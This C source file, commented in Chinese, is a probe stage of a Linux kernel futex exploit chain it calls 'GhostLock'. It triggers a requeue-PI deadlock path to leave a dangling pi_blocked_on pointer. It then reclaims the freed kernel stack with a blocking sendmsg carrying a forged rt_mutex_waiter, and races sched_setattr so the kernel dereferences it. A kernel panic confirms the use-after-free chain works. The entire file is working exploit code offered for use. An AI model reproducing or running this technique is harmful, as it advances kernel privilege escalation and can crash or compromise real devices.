/* ghost_chain_probe.c —— 验证 GhostLock 链是否真的用上我们的伪 waiter
 *
 * 思路（不写任何真实内核对象）：
 *   - 按三 futex 拓扑触发 CMP_REQUEUE_PI -> -EDEADLK，拿到悬空 pi_blocked_on
 *   - waiter 线程返回后立刻用阻塞 sendmsg 把自己 do_futex 帧的 T-0x190 处
 *     改成伪 rt_mutex_waiter：
 *        task     = init_task（本次实验用不到，[5] 之前就崩）
 *        lock     = BAD_LOCK       <- 关键：非映射地址
 *        prio     = 0              <- 必须 != task->prio
 *     tree_entry 三个 qword 全部落成 0（parent=NULL、无子节点），
 *     这是 sendmsg iovec 布局下唯一能构造出的节点形状。
 *   - 另一个线程对 waiter 发 sched_setattr(nice=19)：
 *        rt_mutex_adjust_pi -> 读 pi_blocked_on -> 我们的伪 waiter
 *        -> lock = BAD_LOCK -> raw_spin_trylock(BAD_LOCK) -> 内核取指/取数故障
 *
 * 判读：
 *   设备立即 panic/重启   => 链进入成功（UAF + 载体 + 链入口全部成立）
 *   sched_setattr 一直 ret=0 且不崩 => pi_blocked_on 没被用上（UAF 没成/被清）
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sched.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/time.h>

#include <linux/futex.h>

#define BAD_LOCK 0xdead000000000000ULL

static uint32_t f_wait, f_pi_target, f_pi_chain;
static atomic_int waiter_ready, owner_started, waiter_entered, owner_blocked;
static atomic_int waiter_tid, owner_tid, trigger_go, probe_done;

static long futex_op(uint32_t *uaddr, int op, uint32_t val,
                     const struct timespec *to, uint32_t *uaddr2, uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, to, uaddr2, val3);
}

static int wait_state(int tid, char want, int timeout_ms) {
  char path[64], buf[256];
  if (tid <= 0) return 0;
  snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
  for (int i = 0; i < timeout_ms; i++) {
    FILE *f = fopen(path, "r");
    if (f) { if (fgets(buf, sizeof(buf) - 1, f)) {} fclose(f); }
    char *rp = strchr(buf, ')');
    if (rp && rp[1] == ' ' && rp[2] == want) return 1;
    usleep(1000);
  }
  return 0;
}

/* 阻塞 socket：先塞满，再恢复阻塞 + SNDTIMEO，sendmsg 会在内核里停留 */
static int make_blocked_pair(int fds[2]) {
  int sv[2];
  if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) return -1;
  int sndbuf = 4096;
  setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
  struct timeval tv = { .tv_sec = 0, .tv_usec = 300000 };
  setsockopt(sv[0], SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
  int flags = fcntl(sv[0], F_GETFL, 0);
  fcntl(sv[0], F_SETFL, flags | O_NONBLOCK);
  static unsigned char fill[0x20000];
  memset(fill, 0x41, sizeof(fill));
  while (send(sv[0], fill, sizeof(fill), MSG_NOSIGNAL) > 0) { }
  fcntl(sv[0], F_SETFL, flags);          /* 恢复阻塞 */
  fds[0] = sv[0]; fds[1] = sv[1];
  return 0;
}

static int sched_setattr_nice(int tid, int nice) {
  struct {
    uint32_t size, sched_policy;
    uint64_t sched_flags;
    int32_t sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime, sched_deadline, sched_period;
  } attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = SCHED_NORMAL;
  attr.sched_nice = nice;
  return (int)syscall(SYS_sched_setattr, tid, &attr, 0);
}

static void carrier_sendmsg(uint64_t init_task) {
  int fds[2];
  if (make_blocked_pair(fds) != 0) { fprintf(stderr, "[probe] socket fail\n"); return; }

  static unsigned char payload[0x10000];
  memset(payload, 0x42, sizeof(payload));

  unsigned char name[32];
  memset(name, 0, sizeof(name));
  /* name[0] 落在 T-0x168 = waiter->task */
  memcpy(name + 0x00, &init_task, 8);          /* waiter->task        */
  uint64_t lock = BAD_LOCK - 8;                /* fake rt_mutex       */
  memcpy(name + 0x08, &lock, 8);               /* waiter->lock        */
  uint64_t prio = 0;                           /* != task->prio(120)  */
  memcpy(name + 0x10, &prio, 8);               /* prio(+pad)          */
  uint64_t deadline = 0;
  memcpy(name + 0x18, &deadline, 8);           /* deadline            */

  struct iovec iov[8];
  memset(iov, 0, sizeof(iov));
  iov[0].iov_base = payload; iov[0].iov_len = sizeof(payload);
  /* iov[1..6] = {NULL,0} -> tree_entry = {parent=0(black root), r=0, l=0}
   * iov[7]    = {NULL,0} -> pi_tree   = {0,0,0} */
  iov[7].iov_base = NULL; iov[7].iov_len = 0;

  struct msghdr mh;
  memset(&mh, 0, sizeof(mh));
  mh.msg_name = name;
  mh.msg_namelen = sizeof(name);   /* 32 -> 正好覆盖 task/lock/prio/deadline */
  mh.msg_iov = iov;
  mh.msg_iovlen = 8;

  errno = 0;
  int r = (int)sendmsg(fds[0], &mh, MSG_NOSIGNAL);   /* 阻塞 ~300ms */
  fprintf(stderr, "[probe] sendmsg ret=%d errno=%d\n", r, errno);
  close(fds[1]); close(fds[0]);
}

static void *waiter_thread(void *arg) {
  (void)arg;
  atomic_store(&waiter_tid, (int)syscall(SYS_gettid));
  long r = futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  fprintf(stderr, "[probe] waiter LOCK_PI(chain) ret=%ld errno=%d\n", r, errno);
  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_started)) usleep(500);

  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  ts.tv_nsec += 500000000;          /* 500ms：requeue 之后本地超时返回 */
  if (ts.tv_nsec >= 1000000000) { ts.tv_nsec -= 1000000000; ts.tv_sec += 1; }
  atomic_store(&waiter_entered, 1);
  errno = 0;
  long w = futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &ts, &f_pi_target, 0);
  fprintf(stderr, "[probe] waiter WAIT_REQUEUE_PI ret=%ld errno=%d -> reclaim\n", w, errno);

  /* 回收：这 300ms 内内核栈帧活着，consumer 同时打 sched_setattr */
  carrier_sendmsg(0xffffff8008080000ULL);   /* 值无所谓，[5] 先崩 */
  atomic_store(&probe_done, 1);
  for (;;) sleep(1);
  return NULL;
}

static void *owner_thread(void *arg) {
  (void)arg;
  atomic_store(&owner_tid, (int)syscall(SYS_gettid));
  long r = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  fprintf(stderr, "[probe] owner LOCK_PI(target) ret=%ld errno=%d\n", r, errno);
  while (!atomic_load(&waiter_ready)) usleep(500);
  atomic_store(&owner_started, 1);
  atomic_store(&owner_blocked, 1);
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  for (;;) sleep(1);
  return NULL;
}

static void *consumer_thread(void *arg) {
  (void)arg;
  while (!atomic_load(&trigger_go)) usleep(200);
  int tid = atomic_load(&waiter_tid);
  /* waiter 500ms 超时返回 -> 立刻 sendmsg 占住 300ms 窗口；
   * 从 400ms 开始打，正好落进窗口。 */
  usleep(400000);
  for (int i = 0; i < 3000; i++) {
    errno = 0;
    int r = sched_setattr_nice(tid, 19);
    if (i % 50 == 0)
      fprintf(stderr, "[probe] sched_setattr(tid=%d) #%d ret=%d errno=%d\n", tid, i, r, errno);
    usleep(500);
  }
  return NULL;
}

int main(void) {
  setvbuf(stderr, NULL, _IONBF, 0);
  pthread_t wt, ot, ct;
  pthread_create(&wt, NULL, waiter_thread, NULL);
  pthread_create(&ot, NULL, owner_thread, NULL);
  pthread_create(&ct, NULL, consumer_thread, NULL);

  while (!atomic_load(&waiter_entered) || !atomic_load(&owner_blocked)) usleep(1000);
  int o = wait_state(atomic_load(&owner_tid), 'S', 5000);
  int w = wait_state(atomic_load(&waiter_tid), 'S', 5000);
  fprintf(stderr, "[probe] gate owner=%d waiter=%d\n", o, w);

  errno = 0;
  long r = futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (const struct timespec *)1,
                    &f_pi_target, 0);
  fprintf(stderr, "[probe] CMP_REQUEUE_PI ret=%ld errno=%d (%s) %s\n", r, errno,
          strerror(errno), (r == -1 && errno == EDEADLK) ? "TRIGGER-OK" : "TRIGGER-BAD");

  atomic_store(&trigger_go, 1);      /* waiter 一返回就盯住它的 300ms 窗口 */

  for (int i = 0; i < 8000; i++) {   /* 8s 内如果没崩就是没进链 */
    if (atomic_load(&probe_done)) break;
    usleep(1000);
  }
  usleep(800000);
  fprintf(stderr, "[probe] SURVIVED: chain not entered (or pi_blocked_on==NULL)\n");
  _exit(0);
}
